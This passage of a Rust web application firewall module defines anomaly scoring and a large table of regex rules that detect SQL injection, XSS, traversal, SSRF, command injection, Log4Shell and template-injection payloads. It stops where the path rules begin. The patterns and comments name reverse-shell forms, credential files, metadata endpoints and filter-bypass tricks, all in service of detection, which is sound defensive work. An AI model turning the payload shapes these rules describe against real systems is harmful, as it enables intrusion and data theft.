// SPDX-FileCopyrightText: 2025-2026 PQCrypta <contact@pqcrypta.com>
//
// SPDX-License-Identifier: MIT OR Apache-2.0

//! Web Application Firewall (WAF) module
//!
//! Pattern-based request inspection covering OWASP Top 10 (2021) attack vectors:
//!
//! A01 Broken Access Control     — Path traversal, path confusion, scanner probe paths
//! A02 Cryptographic Failures    — (enforced at TLS layer, not WAF layer)
//! A03 Injection                 — SQLi, NoSQLi, command injection, SSTI, expression injection
//! A04 Insecure Design           — (architectural, not WAF-detectable at runtime)
//! A05 Security Misconfiguration — (handled at config validation, not request WAF)
//! A06 Vulnerable Components     — JNDI/Log4Shell lookup injection
//! A07 Auth Failures             — Login brute-force patterns (excessive auth params)
//! A08 Software and Data Integrity — Deserialization (Java/PHP object injection)
//! A09 Logging Failures          — (architectural, not WAF)
//! A10 SSRF                      — SSRF patterns (private IP ranges, metadata endpoints)
//!
//! Additionally covers:
//! - XSS (cross-site scripting)
//! - XXE (XML external entity injection)
//! - Local/remote file inclusion via URL stream wrappers
//! - CRLF injection / HTTP response splitting
//! - JavaScript prototype pollution
//! - GraphQL schema introspection
//! - Request smuggling and header anomalies (structural, not regex)
//! - User-defined custom patterns
//!
//! # Engine design
//!
//! Every rule lives in one of three static tables, by what it inspects
//! (`PAYLOAD_RULES`, `PATH_RULES`, `UA_RULES`), each entry carrying a stable
//! identifier (`PQW-<CATEGORY>-<NNN>`), a category, a severity and its target.
//! Identifiers are what appear in logs, audit records and metrics — the engine
//! used to name a rule by the first 40 characters of its own regex source, which
//! made every log line unstable against pattern edits and leaked the ruleset to
//! anyone who could read a 403.
//!
//! Rules are compiled into per-scope [`RegexSet`]s, so one pass over an input
//! evaluates every pattern for that scope simultaneously rather than looping a
//! `Vec<Regex>`. This is also what makes anomaly scoring affordable: the engine
//! sees *all* rules a request triggers, not just the first.
//!
//! # Scoring
//!
//! A match contributes its severity's score (Low 3, Medium 5, High 8, Critical
//! 10). A request is blocked when the accumulated score reaches
//! `waf.anomaly_threshold` (default 5). At that default any single Medium or
//! higher rule blocks on its own — the historical behaviour — while genuinely
//! ambiguous signals are Low and need corroboration before they cost a visitor a
//! 403. That is the tuning knob the old first-match-wins engine did not have:
//! `(?i)localhost` in a query string was a 403 by itself.

use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Arc;

use axum::http::HeaderMap;
use percent_encoding::percent_decode_str;
use regex::{Regex, RegexSet, RegexSetBuilder};
use tracing::debug;

use crate::config::WafConfig;
use crate::waf_crs::{CrsHead, CrsLayer, CrsOutcome, CrsTransaction};

/// Severity of a WAF rule match
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Severity {
    /// Below the corroboration floor: a bare indicator that is only meaningful
    /// alongside a real attack vector (e.g. a loopback address mentioned in
    /// prose). Several together still do not reach the block threshold.
    Info,
    Low,
    Medium,
    High,
    Critical,
}

impl Severity {
    /// Anomaly score contributed by one match at this severity.
    ///
    /// Medium equals the default threshold so a single Medium rule blocks by
    /// itself. Low is below the threshold but more than half of it, so one weak
    /// signal is never enough and two corroborating ones are.
    pub const fn score(self) -> u32 {
        match self {
            Severity::Info => 1,
            Severity::Low => 3,
            Severity::Medium => 5,
            Severity::High => 8,
            Severity::Critical => 10,
        }
    }

    pub const fn as_str(self) -> &'static str {
        match self {
            Severity::Info => "info",
            Severity::Low => "low",
            Severity::Medium => "medium",
            Severity::High => "high",
            Severity::Critical => "critical",
        }
    }
}

/// Rule category. Each maps to a config toggle so a category can be tuned off
/// without editing patterns.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Category {
    Sqli,
    Xss,
    PathTraversal,
    NoSqli,
    Ssrf,
    CmdInjection,
    Xxe,
    Deserialization,
    Jndi,
    Ssti,
    FileInclusion,
    CrlfInjection,
    ProtoPollution,
    GraphQl,
    ScannerProbe,
    BadBotUa,
    Anomaly,
    Custom,
}

impl Category {
    pub const fn as_str(self) -> &'static str {
        match self {
            Category::Sqli => "sqli",
            Category::Xss => "xss",
            Category::PathTraversal => "path-traversal",
            Category::NoSqli => "nosqli",
            Category::Ssrf => "ssrf",
            Category::CmdInjection => "cmd-injection",
            Category::Xxe => "xxe",
            Category::Deserialization => "deser",
            Category::Jndi => "jndi",
            Category::Ssti => "ssti",
            Category::FileInclusion => "file-inclusion",
            Category::CrlfInjection => "crlf-injection",
            Category::ProtoPollution => "proto-pollution",
            Category::GraphQl => "graphql",
            Category::ScannerProbe => "scanner-probe",
            Category::BadBotUa => "bad-bot-ua",
            Category::Anomaly => "request-anomaly",
            Category::Custom => "custom",
        }
    }

    /// Whether this category is switched on in config.
    fn enabled(self, config: &WafConfig) -> bool {
        match self {
            Category::Sqli => config.sqli,
            Category::Xss => config.xss,
            Category::PathTraversal => config.path_traversal,
            Category::NoSqli => config.nosqli,
            Category::Ssrf => config.ssrf,
            Category::CmdInjection => config.cmd_injection,
            Category::Xxe => config.xxe,
            Category::Deserialization => config.deserialization,
            Category::Jndi => config.jndi,
            Category::Ssti => config.ssti,
            Category::FileInclusion => config.file_inclusion,
            Category::CrlfInjection => config.crlf_injection,
            Category::ProtoPollution => config.proto_pollution,
            Category::GraphQl => config.graphql,
            Category::ScannerProbe => config.scanner_probe,
            Category::BadBotUa => config.block_scanner_uas,
            Category::Anomaly => config.request_anomaly,
            Category::Custom => true,
        }
    }
}

/// Which part of a request a rule is evaluated against.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Scope {
    /// Path, query, scanned headers and body — the general payload surface.
    Payload,
    /// Request path only. Used for probe paths, where the path *is* the signal
    /// and matching the same string in a query parameter would be a false alarm.
    Path,
    /// User-Agent header only.
    UserAgent,
}

/// One rule in the static table.
struct RuleDef {
    id: &'static str,
    category: Category,
    severity: Severity,
    scope: Scope,
    pattern: &'static str,
}

impl RuleDef {
    const fn payload(
        id: &'static str,
        category: Category,
        severity: Severity,
        pattern: &'static str,
    ) -> Self {
        Self {
            id,
            category,
            severity,
            scope: Scope::Payload,
            pattern,
        }
    }

    const fn path(id: &'static str, severity: Severity, pattern: &'static str) -> Self {
        Self {
            id,
            category: Category::ScannerProbe,
            severity,
            scope: Scope::Path,
            pattern,
        }
    }

    const fn ua(id: &'static str, severity: Severity, pattern: &'static str) -> Self {
        Self {
            id,
            category: Category::BadBotUa,
            severity,
            scope: Scope::UserAgent,
            pattern,
        }
    }
}

/// Payload rules — evaluated against path, query, scanned headers and body.
///
/// Identifiers are stable and must not be reused for a different rule: they are
/// referenced by `waf.exclusions` in operator config and appear as metric
/// labels. Retire an identifier rather than repurposing it.
#[rustfmt::skip]
const PAYLOAD_RULES: &[RuleDef] = &[
    // ---------------------------------------------------------------------
    // A03 — SQL injection
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-SQLI-001", Category::Sqli, Severity::High,
        r"(?i)(\b(union\s+select|select\s+.*\s+from|insert\s+into|delete\s+from|drop\s+(table|database)|alter\s+table|exec(\s|\()|execute\s*\()\b)"),
    // A quoted break-out into a tautology: ' OR 1=1, ' or (((0x67=0x67)))
    RuleDef::payload("PQW-SQLI-002", Category::Sqli, Severity::High,
        r#"(?i)('|")\s*(or|and)\s+\(*\s*('|")?(0x[0-9a-f]+|\d+)('|")?\s*\)*\s*=\s*\(*\s*('|")?(0x[0-9a-f]+|\d+)"#),
    RuleDef::payload("PQW-SQLI-003", Category::Sqli, Severity::High,
        r"(?i)\bor\s+1\s*=\s*1"),
    RuleDef::payload("PQW-SQLI-004", Category::Sqli, Severity::High,
        r"(?i)\b(sleep|benchmark|waitfor\s+delay)\s*\("),
    // Stacked query: a statement after `;` or a comment. The keyword alone is
    // not one: `(;|--)\s*(drop|select|update|...)` with no word boundary read
    // `;q=0.9, updated` or `; created=` in an ordinary header as SQL, and
    // refused DuckDuckBot's every request for `/`. A statement has its shape.
    RuleDef::payload("PQW-SQLI-005", Category::Sqli, Severity::High,
        r"(?i)(;|--)\s*(drop\s+(table|database|schema|view|index|user|function|procedure)\b|select\s+(\*|[\w@`\x22\[(]+[\s,]|\d|null\b|@@)|insert\s+into\b|update\s+[\w`\x22\[.]+\s+set\b|delete\s+from\b|create\s+(table|database|schema|view|index|user|function|procedure|trigger)\b|alter\s+(table|database|user|system)\b)"),
    // Quoted-string equality. Ambiguous enough to appear in prose and in JSON
    // payloads, so it corroborates rather than blocks alone.
    RuleDef::payload("PQW-SQLI-006", Category::Sqli, Severity::Low,
        r"'[^']*'(\s*(or|and)\s+'[^']*')*\s*=\s*'"),
    RuleDef::payload("PQW-SQLI-007", Category::Sqli, Severity::High,
        r"(?i)\b(information_schema|sys\.tables|sysobjects|syscolumns)\b"),
    RuleDef::payload("PQW-SQLI-008", Category::Sqli, Severity::Critical,
        r"(?i)(xp_cmdshell|sp_execute|sp_executesql)"),
    RuleDef::payload("PQW-SQLI-009", Category::Sqli, Severity::High,
        r"(?i)\bload_file\s*\("),
    RuleDef::payload("PQW-SQLI-010", Category::Sqli, Severity::Critical,
        r"(?i)\binto\s+(outfile|dumpfile)\s+"),
    // SQL comment evasion: OR/AND separated by /**/ or /*!...*/ or + (MySQL)
    RuleDef::payload("PQW-SQLI-011", Category::Sqli, Severity::High,
        r"(?i)'\s*(/\*.*?\*/|/\*!.*?\*/|\+)\s*(or|and)\s*(/\*.*?\*/|\+)?\s*['\d]"),
    // MySQL executable comments carrying SQL keywords, with or without the
    // server version: /*!OR*/ /*!50000UNION*/ /*!12345SELECT 1*/
    RuleDef::payload("PQW-SQLI-012", Category::Sqli, Severity::High,
        r"(?i)/\*!\d*\s*(or|and|union|select|insert|delete|drop|update|exec|execute|sleep|benchmark)\b"),
    // Encoded whitespace (newline/tab) as SQL token separator: 1'%0aOR%0a1=1
    RuleDef::payload("PQW-SQLI-013", Category::Sqli, Severity::High,
        r"(?i)'(%0[ad]|%09|\s)+(or|and)(%0[ad]|%09|\s)+['\d]"),
    // Trailing SQL comment injection: auth bypass via 'admin'-- or username'--
    RuleDef::payload("PQW-SQLI-014", Category::Sqli, Severity::Medium,
        r"(?i)'\s*(-{2}|#)\s*$"),
    RuleDef::payload("PQW-SQLI-015", Category::Sqli, Severity::Medium,
        r"(?i)'\s*(-{2}|#)\s+"),
    // Stacked-query and time-based blind probes not covered above.
    RuleDef::payload("PQW-SQLI-016", Category::Sqli, Severity::High,
        r"(?i)\b(pg_sleep|dbms_pipe\.receive_message|utl_inaddr|utl_http)\s*\("),
    RuleDef::payload("PQW-SQLI-017", Category::Sqli, Severity::High,
        r"(?i)\b(extractvalue|updatexml)\s*\(\s*\d*\s*,"),
    RuleDef::payload("PQW-SQLI-018", Category::Sqli, Severity::High,
        r"(?i)\bunion\b[\s\S]{0,32}?\ball\b[\s\S]{0,32}?\bselect\b"),

    // ---------------------------------------------------------------------
    // XSS
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-XSS-001", Category::Xss, Severity::Medium, r"(?i)<\s*script[^>]*>"),
    RuleDef::payload("PQW-XSS-002", Category::Xss, Severity::Medium, r"(?i)</\s*script\s*>"),
    RuleDef::payload("PQW-XSS-003", Category::Xss, Severity::Medium, r"(?i)\bjavascript\s*:"),
    RuleDef::payload("PQW-XSS-004", Category::Xss, Severity::Medium,
        r"(?i)\bon(error|load|click|mouseover|focus|blur|change|submit|reset|select|keydown|keyup|keypress|mousedown|mouseup|mousemove|dblclick|contextmenu|drag|drop|scroll|resize|unload|beforeunload|hashchange|popstate|message|storage|online|offline|pagehide|pageshow|visibilitychange)\s*="),
    RuleDef::payload("PQW-XSS-005", Category::Xss, Severity::Medium, r"(?i)\beval\s*\("),
    RuleDef::payload("PQW-XSS-006", Category::Xss, Severity::Medium,
        r"(?i)\bdocument\.(cookie|write|location)"),
    RuleDef::payload("PQW-XSS-007", Category::Xss, Severity::Medium,
        r"(?i)\bwindow\.(location|open|eval)"),
    RuleDef::payload("PQW-XSS-008", Category::Xss, Severity::High,
        r#"(?i)<\s*(img|iframe|object|embed|link|meta|style|body|input|form|a)\s[^>]*\b(src|href|data|action|formaction)\s*=\s*['"]?\s*javascript:"#),
    RuleDef::payload("PQW-XSS-009", Category::Xss, Severity::Medium, r"(?i)expression\s*\("),
    RuleDef::payload("PQW-XSS-010", Category::Xss, Severity::Medium, r"(?i)vbscript\s*:"),
    RuleDef::payload("PQW-XSS-011", Category::Xss, Severity::High,
        r"(?i)<\s*svg[^>]*>.*\bon\w+\s*="),
    RuleDef::payload("PQW-XSS-012", Category::Xss, Severity::Medium, r"(?i)data\s*:\s*text/html"),
    // Modern event handlers absent from the 2021-era list above. Pointer,
    // animation and transition events fire without user interaction and are the
    // current standard bypass for handler allowlists built from the old set.
    RuleDef::payload("PQW-XSS-013", Category::Xss, Severity::Medium,
        r"(?i)\bon(pointer(down|up|over|out|enter|leave|move|cancel)|animation(start|end|iteration)|transition(start|end|run|cancel)|toggle|beforeinput|input|invalid|wheel|auxclick|securitypolicyviolation|formdata|slotchange|cuechange|ended|playing|waiting|loadstart|loadedmetadata)\s*="),
    // srcdoc smuggles a whole document past attribute-level filters.
    RuleDef::payload("PQW-XSS-014", Category::Xss, Severity::High,
        r"(?i)<[^>]*\bsrcdoc\s*="),
    // <base href> rebases every relative URL on the page onto an attacker host.
    RuleDef::payload("PQW-XSS-015", Category::Xss, Severity::High,
        r"(?i)<\s*base\s[^>]*\bhref\s*="),
    RuleDef::payload("PQW-XSS-016", Category::Xss, Severity::Medium,
        r"(?i)\bString\.fromCharCode\s*\("),
    RuleDef::payload("PQW-XSS-017", Category::Xss, Severity::Medium,
        r"(?i)<\s*(iframe|object|embed|template|portal)[\s>]"),
    RuleDef::payload("PQW-XSS-018", Category::Xss, Severity::Medium,
        r"(?i)\b(atob|unescape|decodeURIComponent)\s*\(\s*['\x22]"),

    // ---------------------------------------------------------------------
    // A01 — Path traversal and path confusion
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-TRAV-001", Category::PathTraversal, Severity::High, r"\.\./"),
    RuleDef::payload("PQW-TRAV-002", Category::PathTraversal, Severity::High, r"\.\.\\"),
    RuleDef::payload("PQW-TRAV-003", Category::PathTraversal, Severity::High, r"(?i)%2e%2e[%/\\]"),
    RuleDef::payload("PQW-TRAV-004", Category::PathTraversal, Severity::High,
        r"(?i)%252e%252e[%/\\]"),
    RuleDef::payload("PQW-TRAV-005", Category::PathTraversal, Severity::High, r"\x00"),
    RuleDef::payload("PQW-TRAV-006", Category::PathTraversal, Severity::High, r"(?i)%00"),
    RuleDef::payload("PQW-TRAV-007", Category::PathTraversal, Severity::High, r"(?i)(\.\./){2,}"),
    RuleDef::payload("PQW-TRAV-008", Category::PathTraversal, Severity::High, r"(?i)(\.\.%2f){2,}"),
    RuleDef::payload("PQW-TRAV-009", Category::PathTraversal, Severity::High, r"(?i)(\.\.%5c){2,}"),
    // Overlong UTF-8 encodings of '.' and '/' — the IIS/Tomcat unicode bypass.
    RuleDef::payload("PQW-TRAV-010", Category::PathTraversal, Severity::High,
        r"(?i)%c0%ae%c0%ae"),
    RuleDef::payload("PQW-TRAV-011", Category::PathTraversal, Severity::High,
        r"(?i)%(c0%af|c1%9c|e0%80%af|c0%2f|c0%5c)"),
    RuleDef::payload("PQW-TRAV-012", Category::PathTraversal, Severity::High,
        r"(?i)%u(002e|002f|005c|ff0e|2215)"),
    // Path-parameter confusion: `..;/` reaches a parent segment on containers
    // that strip `;`-parameters after the security filter has run.
    RuleDef::payload("PQW-TRAV-013", Category::PathTraversal, Severity::High,
        r"(?i)\.\.;[/\\]"),
    // Named targets. High signal on their own — nothing legitimate here asks
    // for /etc/shadow.
    RuleDef::payload("PQW-TRAV-014", Category::PathTraversal, Severity::Critical,
        r"(?i)/etc/(passwd|shadow|group|hosts|hostname|shells)\b"),
    RuleDef::payload("PQW-TRAV-015", Category::PathTraversal, Severity::Critical,
        r"(?i)[/\\](windows|winnt)[/\\](win\.ini|system32|system\.ini)"),
    RuleDef::payload("PQW-TRAV-016", Category::PathTraversal, Severity::High,
        r"(?i)/proc/self/(environ|cmdline|fd)"),

    // ---------------------------------------------------------------------
    // A03 — NoSQL injection
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-NOSQL-001", Category::NoSqli, Severity::Medium,
        r"(?i)\$\s*(where|gt|gte|lt|lte|ne|eq|in|nin|or|and|not|nor|exists|type|mod|regex|text)\b"),
    RuleDef::payload("PQW-NOSQL-002", Category::NoSqli, Severity::Medium,
        r"(?i)\$\s*regex\s*[:\{]"),
    RuleDef::payload("PQW-NOSQL-003", Category::NoSqli, Severity::Medium,
        r#"\{\s*"\$[a-zA-Z]+"\s*:"#),
    RuleDef::payload("PQW-NOSQL-004", Category::NoSqli, Severity::High,
        r"(?i)\$\s*javascript\s*:"),
    RuleDef::payload("PQW-NOSQL-005", Category::NoSqli, Severity::High,
        r"(?i)\$\s*accumulator\s*[:\{]"),
    RuleDef::payload("PQW-NOSQL-006", Category::NoSqli, Severity::High,
        r"(?i)\$\s*function\s*[:\{]"),

    // ---------------------------------------------------------------------
    // A10 — SSRF
    // ---------------------------------------------------------------------
    // Link-local and cloud metadata: unambiguous, blocks alone.
    RuleDef::payload("PQW-SSRF-001", Category::Ssrf, Severity::Critical, r"169\.254\.169\.254"),
    RuleDef::payload("PQW-SSRF-002", Category::Ssrf, Severity::High, r"(?i)169\.254\."),
    RuleDef::payload("PQW-SSRF-003", Category::Ssrf, Severity::Critical,
        r"(?i)metadata\.(google\.internal|azure\.com|oraclecloud\.com)"),
    RuleDef::payload("PQW-SSRF-004", Category::Ssrf, Severity::Critical, r"100\.100\.100\.200"),
    // Non-HTTP URL schemes in a parameter.
    RuleDef::payload("PQW-SSRF-005", Category::Ssrf, Severity::High, r"(?i)file\s*://"),
    RuleDef::payload("PQW-SSRF-006", Category::Ssrf, Severity::High, r"(?i)dict\s*://"),
    RuleDef::payload("PQW-SSRF-007", Category::Ssrf, Severity::High, r"(?i)gopher\s*://"),
    RuleDef::payload("PQW-SSRF-008", Category::Ssrf, Severity::Medium, r"(?i)\bldaps?\s*://"),
    RuleDef::payload("PQW-SSRF-009", Category::Ssrf, Severity::Medium, r"(?i)\bftps?\s*://"),
    // Loopback in its various spellings. Individually weak — "localhost" occurs
    // in documentation, changelogs and support tickets, and blocking on it alone
    // was a standing false-positive source — so these corroborate.
    RuleDef::payload("PQW-SSRF-010", Category::Ssrf, Severity::Info, r"127\.\d+\.\d+\.\d+"),
    RuleDef::payload("PQW-SSRF-011", Category::Ssrf, Severity::Info, r"\[::1\]"),
    RuleDef::payload("PQW-SSRF-012", Category::Ssrf, Severity::Info, r"(?i)localhost"),
    RuleDef::payload("PQW-SSRF-013", Category::Ssrf, Severity::Medium, r"(?i)0x7f0{0,4}0001"),
    RuleDef::payload("PQW-SSRF-014", Category::Ssrf, Severity::Medium, r"\b2130706433\b"),
    RuleDef::payload("PQW-SSRF-015", Category::Ssrf, Severity::Medium, r"(?i)\b0177\.0\.0\.1\b"),
    RuleDef::payload("PQW-SSRF-016", Category::Ssrf, Severity::Medium,
        r"(?i)\[::ffff:(127|10|192\.168|169\.254)\."),

    // ---------------------------------------------------------------------
    // A03 — OS command injection
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-CMD-001", Category::CmdInjection, Severity::Critical,
        r"(?i)(;|\||`|&&|\|\|)\s*(ls|cat|id|whoami|uname|nc|curl|wget|bash|sh|cmd|powershell|python|perl|ruby|php|nmap|ping|traceroute)\b"),
    // Command substitution. `$(...)` and backticks appear in shell examples,
    // CI logs and template syntax, so they corroborate rather than block alone.
    RuleDef::payload("PQW-CMD-002", Category::CmdInjection, Severity::Low, r"\$\s*\([^)]*\)"),
    RuleDef::payload("PQW-CMD-003", Category::CmdInjection, Severity::Low, r"`[^`]+`"),
    RuleDef::payload("PQW-CMD-004", Category::CmdInjection, Severity::High, r"(?i)\bsystem\s*\("),
    RuleDef::payload("PQW-CMD-005", Category::CmdInjection, Severity::High, r"(?i)\bpassthru\s*\("),
    RuleDef::payload("PQW-CMD-006", Category::CmdInjection, Severity::Critical,
        r"(?i)\bshell_exec\s*\("),
    RuleDef::payload("PQW-CMD-007", Category::CmdInjection, Severity::High, r"(?i)\bpopen\s*\("),
    RuleDef::payload("PQW-CMD-008", Category::CmdInjection, Severity::High,
        r"(?i)\bproc_open\s*\("),
    // Bare `exec(` is a substring of ordinary programming prose and of the
    // regex/JS documentation this site publishes. Low so it needs company.
    RuleDef::payload("PQW-CMD-009", Category::CmdInjection, Severity::Low, r"(?i)\bexec\s*\("),
    // Shell metacharacter tricks used to defeat space and keyword filters.
    RuleDef::payload("PQW-CMD-010", Category::CmdInjection, Severity::Critical,
        r"(?i)\$\{IFS\}"),
    RuleDef::payload("PQW-CMD-011", Category::CmdInjection, Severity::Critical,
        r"(?i)\bnc\s+(-[a-z]*e[a-z]*)\s"),
    RuleDef::payload("PQW-CMD-012", Category::CmdInjection, Severity::High,
        r"(?i)[;|&]\s*(rm|mv|chmod|chown|kill|dd|mkfifo)\s+-"),
    RuleDef::payload("PQW-CMD-013", Category::CmdInjection, Severity::High,
        r"(?i)\|\s*(base64|xxd|od|openssl)\b"),
    RuleDef::payload("PQW-CMD-014", Category::CmdInjection, Severity::Critical,
        r"(?i)\b(bash|sh)\s+-i\s+>&\s*/dev/(tcp|udp)/"),
    // A command-substitution wrapper around a recognised command is
    // unambiguous — `$(id)`, `` `whoami` ``, `${cat}` — unlike the bare
    // substitution syntax above, which appears in shell docs and stays Low.
    RuleDef::payload("PQW-CMD-015", Category::CmdInjection, Severity::High,
        r"(?i)[$`]\{?\(?\s*(id|whoami|uname|hostname|pwd|cat|ls|dir|env|set|ps|netstat|ifconfig|ip|curl|wget|nc|ncat|bash|sh|zsh|python[0-9]?|perl|ruby|php|powershell)\b"),

    // ---------------------------------------------------------------------
    // A08 — XXE
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-XXE-001", Category::Xxe, Severity::High, r"(?i)<!ENTITY"),
    RuleDef::payload("PQW-XXE-002", Category::Xxe, Severity::Critical,
        r#"(?i)SYSTEM\s+['"]file://"#),
    RuleDef::payload("PQW-XXE-003", Category::Xxe, Severity::High,
        r#"(?i)SYSTEM\s+['"]https?://"#),
    RuleDef::payload("PQW-XXE-004", Category::Xxe, Severity::High, r"(?i)<!DOCTYPE[^>]+\["),
    // A bare parameter-entity reference is indistinguishable from ordinary text
    // containing a percent sign followed by a word and a semicolon, so it only
    // counts when something else also matches.
    RuleDef::payload("PQW-XXE-005", Category::Xxe, Severity::Low,
        r"(?i)%[a-zA-Z][a-zA-Z0-9]*;"),

    // ---------------------------------------------------------------------
    // A08 — Insecure deserialization
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-DESER-001", Category::Deserialization, Severity::Critical, r"rO0AB"),
    RuleDef::payload("PQW-DESER-002", Category::Deserialization, Severity::Critical,
        r#"(?i)O:\d+:"[a-zA-Z_][a-zA-Z0-9_\\]*""#),
    RuleDef::payload("PQW-DESER-003", Category::Deserialization, Severity::Critical,
        r"(?i)aced0005"),
    RuleDef::payload("PQW-DESER-004", Category::Deserialization, Severity::Critical,
        r"(?i)java\.lang\.(Runtime|ProcessBuilder|Class)"),
    RuleDef::payload("PQW-DESER-005", Category::Deserialization, Severity::High,
        r"(?i)sun\.reflect\."),
    RuleDef::payload("PQW-DESER-006", Category::Deserialization, Severity::High,
        r"(?i)com\.sun\.org\.apache\.xml\.internal\.security\.utils\.Base64"),
    RuleDef::payload("PQW-DESER-007", Category::Deserialization, Severity::Critical,
        r"(?i)(org\.apache\.commons\.collections|com\.thoughtworks\.xstream|org\.springframework\.beans\.factory\.config\.PropertyPathFactoryBean)"),
    RuleDef::payload("PQW-DESER-008", Category::Deserialization, Severity::High,
        r"(?i)(__reduce__|__reduce_ex__|pickle\.loads|cPickle)"),
    RuleDef::payload("PQW-DESER-009", Category::Deserialization, Severity::High,
        r"(?i)!!(python/object|ruby/object|com\.sun)"),

    // ---------------------------------------------------------------------
    // A06 — JNDI / expression-language injection (Log4Shell and relatives)
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-JNDI-001", Category::Jndi, Severity::Critical, r"(?i)\$\{\s*jndi\s*:"),
    RuleDef::payload("PQW-JNDI-002", Category::Jndi, Severity::Critical,
        r"(?i)\$\{[^}]*\b(ldaps?|rmi|dns|iiop|corba|nis|nds|http)\s*:"),
    // Nested lookups exist only to obfuscate: ${${lower:j}ndi:...}
    RuleDef::payload("PQW-JNDI-003", Category::Jndi, Severity::Critical, r"\$\{[^}]*\$\{"),
    RuleDef::payload("PQW-JNDI-004", Category::Jndi, Severity::High,
        r"(?i)\$\{\s*(env|sys|java|lower|upper|date|ctx|main|jvmrunargs|sd|k8s|web|docker|spring|bundle)\s*:"),
    // OGNL / SpEL, as used against Struts2 and Spring.
    RuleDef::payload("PQW-JNDI-005", Category::Jndi, Severity::High,
        r"(?i)%\{[^}]*(@|#)[a-z]"),
    RuleDef::payload("PQW-JNDI-006", Category::Jndi, Severity::High,
        r"(?i)#\{[^}]*(T\(|new\s+|\.getClass\(|getRuntime)"),
    // OGNL with its expression syntax around it: `@ognl.OgnlContext`,
    // `#ognlUtil`, `xwork2.ognl.OgnlUtil`, `(#_memberAccess=...)`. A bare
    // `ognl` matched random base64 -- one in a million four-letter windows --
    // and blocked encryption keys and ciphertexts at critical severity.
    RuleDef::payload("PQW-JNDI-007", Category::Jndi, Severity::Critical,
        r"(?i)([@#.]ognl|\bognl\.|_memberAccess|\bContext\.getRuntime)"),

    // ---------------------------------------------------------------------
    // A03 — Server-side template injection
    // ---------------------------------------------------------------------
    // Sandbox-escape internals. Nothing legitimate references __subclasses__.
    RuleDef::payload("PQW-SSTI-001", Category::Ssti, Severity::Critical,
        r"(?i)__(class|mro|subclasses|globals|builtins|import|base|init)__"),
    RuleDef::payload("PQW-SSTI-002", Category::Ssti, Severity::High,
        r"(?i)\{\{\s*(config|self|request|session|url_for|cycler|joiner|namespace|lipsum|get_flashed_messages|application)\b"),
    // The canonical arithmetic probe: {{7*7}}.
    RuleDef::payload("PQW-SSTI-003", Category::Ssti, Severity::Medium,
        r"\{\{\s*\d+\s*[*+\-/]\s*\d+\s*\}\}"),
    RuleDef::payload("PQW-SSTI-004", Category::Ssti, Severity::Medium,
        r"(?i)\{%\s*(import|include|extends|set|for|if|with|debug)\b"),
    RuleDef::payload("PQW-SSTI-005", Category::Ssti, Severity::High,
        r"(?i)<%=?\s*(system|exec|require|eval|Runtime|ProcessBuilder)\b"),
    // PHP-family template engines (Smarty, Twig, Blade) — {php}...{/php},
    // {$smarty.*}, Twig {{dump()}}, Smarty/Blade block tags {if}...{/if}.
    RuleDef::payload("PQW-SSTI-006", Category::Ssti, Severity::Critical,
        r"(?i)\{\s*/?\s*php\s*\}"),
    RuleDef::payload("PQW-SSTI-007", Category::Ssti, Severity::High,
        r"(?i)\{\$smarty\.(version|template|current_dir|ldelim|rdelim|now|const|config|session|server|get|post|cookies|request|capture)\b"),
    RuleDef::payload("PQW-SSTI-008", Category::Ssti, Severity::High,
        r"(?i)\{\{\s*(dump|include|source|attribute|constant|max|min|range|block|template_from_string)\s*\("),
    RuleDef::payload("PQW-SSTI-009", Category::Ssti, Severity::Medium,
        r"(?i)\{\s*/(if|foreach|section|for|while|block|literal|capture|strip)\s*\}"),

    // ---------------------------------------------------------------------
    // Local / remote file inclusion via URL stream wrappers
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-LFI-001", Category::FileInclusion, Severity::Critical,
        r"(?i)\bphp://(filter|input|stdin|memory|temp|fd)"),
    RuleDef::payload("PQW-LFI-002", Category::FileInclusion, Severity::Critical,
        r"(?i)\bexpect://"),
    RuleDef::payload("PQW-LFI-003", Category::FileInclusion, Severity::High,
        r"(?i)\b(zip|phar|compress\.(zlib|bzip2))://"),
    RuleDef::payload("PQW-LFI-004", Category::FileInclusion, Severity::High,
        r"(?i)\bdata://text/plain"),
    RuleDef::payload("PQW-LFI-005", Category::FileInclusion, Severity::High,
        r"(?i)convert\.(base64-(en|de)code|iconv\.)"),
    RuleDef::payload("PQW-LFI-006", Category::FileInclusion, Severity::Medium,
        r"(?i)\bglob://"),

    // ---------------------------------------------------------------------
    // CRLF injection / HTTP response splitting
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-CRLF-001", Category::CrlfInjection, Severity::High,
        r"(?i)%0d%0a|%0a%0d|%250d%250a"),
    RuleDef::payload("PQW-CRLF-002", Category::CrlfInjection, Severity::Critical,
        r"(?i)(\r\n|%0d%0a|%0a|\n)\s*(set-cookie|location|content-length|content-type|refresh|link)\s*:"),
    RuleDef::payload("PQW-CRLF-003", Category::CrlfInjection, Severity::Medium, r"\r\n"),

    // ---------------------------------------------------------------------
    // JavaScript prototype pollution
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-PROTO-001", Category::ProtoPollution, Severity::High, r"(?i)__proto__"),
    RuleDef::payload("PQW-PROTO-002", Category::ProtoPollution, Severity::High,
        r#"(?i)constructor\s*(\[\s*['"]prototype|\.\s*prototype)"#),
    RuleDef::payload("PQW-PROTO-003", Category::ProtoPollution, Severity::Medium,
        r#"(?i)"prototype"\s*:\s*\{"#),

    // ---------------------------------------------------------------------
    // GraphQL introspection (off by default — legitimate for public schemas)
    // ---------------------------------------------------------------------
    RuleDef::payload("PQW-GQL-001", Category::GraphQl, Severity::Medium, r"\b__schema\b"),
    RuleDef::payload("PQW-GQL-002", Category::GraphQl, Severity::Medium, r"\b__type\s*\("),
];

/// Scanner / reconnaissance probe paths — matched against `req.path` only.
///
/// These paths have no legitimate use here, and matching them in a query string
/// or body instead would fire on any page that merely *discusses* them (this
/// site publishes security documentation that names most of them).
#[rustfmt::skip]
const PATH_RULES: &[RuleDef] = &[
